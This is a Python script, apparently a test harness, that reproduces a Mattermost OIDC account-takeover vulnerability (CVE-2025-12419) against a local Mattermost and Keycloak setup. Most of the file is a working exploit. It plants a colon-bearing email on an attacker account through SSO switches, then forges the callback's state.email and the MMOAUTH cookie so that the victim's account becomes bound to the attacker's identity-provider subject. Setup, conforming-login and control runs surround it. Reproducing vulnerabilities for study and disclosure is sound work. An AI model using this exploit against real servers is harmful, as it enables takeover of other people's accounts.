"""Scenarios of the Mattermost case (CVE-2025-12419 / GHSA-3x39-62h4-f8j6), driven with python requests.
  setup      first-run setup: admin, team, victim (email/password) and attacker (email/password) accounts
  conforming normal OIDC login of mm-carol (browser via UA_PROXY)
  prep       attacker's preparation (no UA_PROXY; run it with the back channel direct to Keycloak, outside the capture)
  capture    the attack proper after prep (browser via UA_PROXY): email->SSO switch with the colon-bearing email,
             Keycloak login as mm-att-b, callback with state.email and the MMOAUTH cookie changed
  capture-control  as capture, but only state.email is changed (cookie as issued): must fail on every release
  attack / attack-control  prep + capture (+ an SSO login of mm-att-b as a check), for standalone use
The outcome of prep/capture is read with the admin API only (no further OIDC flow): 'outcome: TAKEOVER ...' when the
victim's account is now bound to mm-att-b's Keycloak subject. Fresh instance + setup for every run.
Usage: python mattermost_flow.py BASE_URL {setup|conforming|attack}   (BASE_URL e.g. http://localhost:5200)
Env: UA_PROXY (optional, e.g. http://127.0.0.1:8081), KC_ENV (path of the Keycloak .env with TEST_USER_PASSWORD).
Prints one line per step; the last line is 'RESULT: ...'. Test values only."""
import base64, html, json, os, re, sys, urllib.parse
import requests

HERE = os.path.dirname(os.path.abspath(__file__))
ENV = dict(l.strip().split('=', 1) for l in open(os.environ.get('KC_ENV', os.path.join(HERE, '..', '..', '..', 'msc-drawer-conformance-keycloak', '.env')))
           if '=' in l and not l.startswith('#'))
KC_PW = ENV['TEST_USER_PASSWORD']          # password of the Keycloak test users mm-* (setup_keycloak.py)
sys.path.insert(0, os.path.join(HERE, '..', '..', '..')); import msc_test_env as T   # MSC_TEST_PASSWORD
MM_PW = T.password()                       # password of the Mattermost email accounts (test value; Mattermost requires upper, lower, digit, symbol)
ADMIN, VICTIM, ATTACKER = 'mmadmin@mm.test', 'victim@mm.test', 'att@mm.test'
COLON_EMAIL = 'victim@mm.test:email_to_sso:z'  # email asserted by Keycloak for mm-att-a (setup_keycloak.py)
BASE = sys.argv[1].rstrip('/')

class Browser(requests.Session):
    def request(self, *a, **kw):
        for c in self.cookies: c.secure = False   # browsers send Secure cookies to http://localhost
        return super().request(*a, **kw)

def session(proxy):
    s = Browser()
    if proxy and os.environ.get('UA_PROXY'): s.proxies = {'http': os.environ['UA_PROXY']}
    s.headers['X-Requested-With'] = 'XMLHttpRequest'
    return s

def step(msg): print(msg, flush=True)

def follow(s, url, kc_user=None, stop_at_callback=False, hops=15):
    """Follows redirects like a browser; authenticates at Keycloak as kc_user. Returns (last response, callback url or None)."""
    for _ in range(hops):
        u = urllib.parse.urlsplit(url)
        if stop_at_callback and u.path.endswith('/signup/openid/complete'):
            return None, url
        r = s.get(url, allow_redirects=False, timeout=30)
        step(f'  GET {u.netloc}{u.path} -> {r.status_code}')
        if r.status_code in (301, 302, 303, 307, 308):
            url = urllib.parse.urljoin(url, r.headers['Location']); continue
        m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]+)"', r.text)
        if m and kc_user:
            r = s.post(html.unescape(m.group(1)), data={'username': kc_user, 'password': KC_PW, 'credentialId': ''}, allow_redirects=False, timeout=30)
            step(f'  POST keycloak login ({kc_user}) -> {r.status_code}')
            if r.status_code not in (302, 303):
                return r, None
            url = r.headers['Location']; continue
        return r, None
    return r, None

def api(s, method, path, token=None, **kw):
    h = {'Authorization': 'Bearer ' + token} if token else {}
    return s.request(method, BASE + '/api/v4' + path, headers=h, timeout=30, **kw)

def login_email(s, email, pw):
    r = api(s, 'POST', '/users/login', json={'login_id': email, 'password': pw})
    return r.headers.get('Token'), r

def me(s):
    r = api(s, 'GET', '/users/me')
    return r.json() if r.status_code == 200 else None

def sso_login(s, kc_user):
    follow(s, BASE + '/oauth/openid/login', kc_user)
    return me(s)

def setup():
    s = session(False)
    for email, user in ((ADMIN, 'mmadmin'), (VICTIM, 'victim'), (ATTACKER, 'att')):
        r = api(s, 'POST', '/users', json={'email': email, 'username': user, 'password': MM_PW})
        step(f'create {email}: {r.status_code}')
    tok, _ = login_email(s, ADMIN, MM_PW)
    r = api(s, 'POST', '/teams', tok, json={'name': 'msc', 'display_name': 'MSC', 'type': 'O'})
    step(f'team: {r.status_code}')
    team = api(s, 'GET', '/teams/name/msc', tok).json()['id']
    for e in (VICTIM, ATTACKER):
        uid = api(s, 'GET', '/users/email/' + e, tok).json()['id']
        step(f'add {e} to team: ' + str(api(s, 'POST', f'/teams/{team}/members', tok, json={'team_id': team, 'user_id': uid}).status_code))
    print('RESULT: setup done')

def conforming():
    s = session(True)
    u = sso_login(s, 'mm-carol')
    print('outcome: ' + (f"logged in as {u['email']} (auth_service={u['auth_service']})" if u else 'login FAILED'))

def switch_to_sso(s, email, pw):
    r = api(s, 'POST', '/users/login/switch', json={'current_service': 'email', 'new_service': 'openid', 'email': email, 'password': pw})
    step(f'POST /api/v4/users/login/switch email->openid ({email}) -> {r.status_code}')
    return r.json().get('follow_link') if r.status_code == 200 else None

def admin():
    s0 = session(False)
    tok, _ = login_email(s0, ADMIN, MM_PW)
    return s0, tok

def prep():
    s0, admin_tok = admin()
    s1 = session(False)
    # 0. the attacker aligns its own profile with what Keycloak asserts for mm-att-a (preferred_username, given_name,
    #    family_name), so that later SSO logins do not re-save (and re-validate) the account
    atok, _ = login_email(s1, ATTACKER, MM_PW)
    r = api(s1, 'PUT', '/users/me/patch', atok, json={'username': 'mm-att-a', 'first_name': 'mm-att-a', 'last_name': COLON_EMAIL})
    step(f'PUT /api/v4/users/me/patch (attacker profile) -> {r.status_code}')
    # 1. switch the attacker's email account to SSO as Keycloak user mm-att-a: Mattermost stores the IdP email unvalidated
    link = switch_to_sso(s1, ATTACKER, MM_PW)
    if not link: print('RESULT: prep FAILED (switch)'); return False
    follow(s1, link, 'mm-att-a')
    a = api(s0, 'GET', '/users/username/mm-att-a', admin_tok).json()
    step(f"attacker account after the switch: email={a['email']!r} auth_service={a['auth_service']!r}")
    if a['email'] != COLON_EMAIL: print('RESULT: prep FAILED (colon email not stored)'); return False
    # 2. log in by SSO as mm-att-a and switch back to email/password, keeping the colon-bearing email
    s2 = session(False)
    u = sso_login(s2, 'mm-att-a')
    step(f"SSO login as mm-att-a: {u and u['email']}")
    r = api(s2, 'POST', '/users/login/switch', s2.cookies.get('MMAUTHTOKEN'),
            json={'current_service': 'openid', 'new_service': 'email', 'email': COLON_EMAIL, 'new_password': MM_PW})
    step(f'POST /api/v4/users/login/switch openid->email -> {r.status_code} {r.text[:80]}')
    print('RESULT: prep ' + ('done' if r.status_code == 200 else 'FAILED')); return r.status_code == 200

def capture(forge_cookie=True):
    s0, admin_tok = admin()
    victim = api(s0, 'GET', '/users/email/' + VICTIM, admin_tok).json()
    step(f"victim {VICTIM}: id={victim['id']} auth_service={victim['auth_service']!r}")
    s3 = session(True)
    link = switch_to_sso(s3, COLON_EMAIL, MM_PW)       # stored token Extra = COLON_EMAIL + ':email_to_sso:' + C
    if not link: print('outcome: attack switch FAILED'); return
    cookie = s3.cookies.get('MMOAUTH')
    _, cb = follow(s3, link, 'mm-att-b', stop_at_callback=True)
    if not cb: print('outcome: no callback'); return
    u = urllib.parse.urlsplit(cb); q = dict(urllib.parse.parse_qsl(u.query))
    st = json.loads(base64.b64decode(q['state']))
    step(f'callback state (as issued): {st}')
    st['email'] = VICTIM                                # state.email: attacker's email -> victim's email
    q['state'] = base64.b64encode(json.dumps(st, separators=(',', ':')).encode()).decode()
    forged = 'z:email_to_sso:' + cookie if forge_cookie else cookie   # MMOAUTH cookie: C -> 'z:email_to_sso:' + C
    step(f"callback state (sent): {st}; MMOAUTH cookie sent: {'z:email_to_sso:<C>' if forge_cookie else '<C> (unchanged)'}")
    r = s3.get(u._replace(query=urllib.parse.urlencode(q)).geturl(), headers={'Cookie': 'MMOAUTH=' + forged}, allow_redirects=False, timeout=30)
    loc = r.headers.get('Location', '')
    step(f'callback: {r.status_code} -> {loc[:120]}')
    v = api(s0, 'GET', '/users/' + victim['id'], admin_tok).json()
    sub = kc_sub('mm-att-b')
    step(f"victim after: email={v['email']!r} auth_service={v['auth_service']!r} auth_data={v.get('auth_data')!r} (mm-att-b sub={sub})")
    taken = v.get('auth_service') == 'openid' and v.get('auth_data') == sub
    print('outcome: ' + (f'TAKEOVER victim account bound to mm-att-b (callback {r.status_code})' if taken else
                         f'no takeover (callback {r.status_code}, victim auth_service={v.get("auth_service")!r})'))
    return victim['id']

def kc_sub(username):
    sys.path.insert(0, os.path.join(HERE, '..', '..', '..', 'msc-drawer-conformance-apps'))
    import setup_realm as S
    _, f = S.call('GET', '/admin/realms/msc-study/users?exact=true&username=' + username, None, S.admin())
    return f[0]['id']

def attack(forge_cookie=True):
    if not prep(): return
    vid = capture(forge_cookie)
    u = sso_login(session(False), 'mm-att-b')
    print('RESULT: ' + ('ACCOUNT TAKEOVER: mm-att-b logged in as the victim account id=' + vid if u and u['id'] == vid else
                        'no takeover' + (f" (mm-att-b logged in as {u['username']} id={u['id']})" if u else ' (mm-att-b login failed)')))

{'setup': setup, 'conforming': conforming, 'prep': prep, 'capture': capture, 'capture-control': lambda: capture(False),
 'attack': attack, 'attack-control': lambda: attack(False)}[sys.argv[2]]()
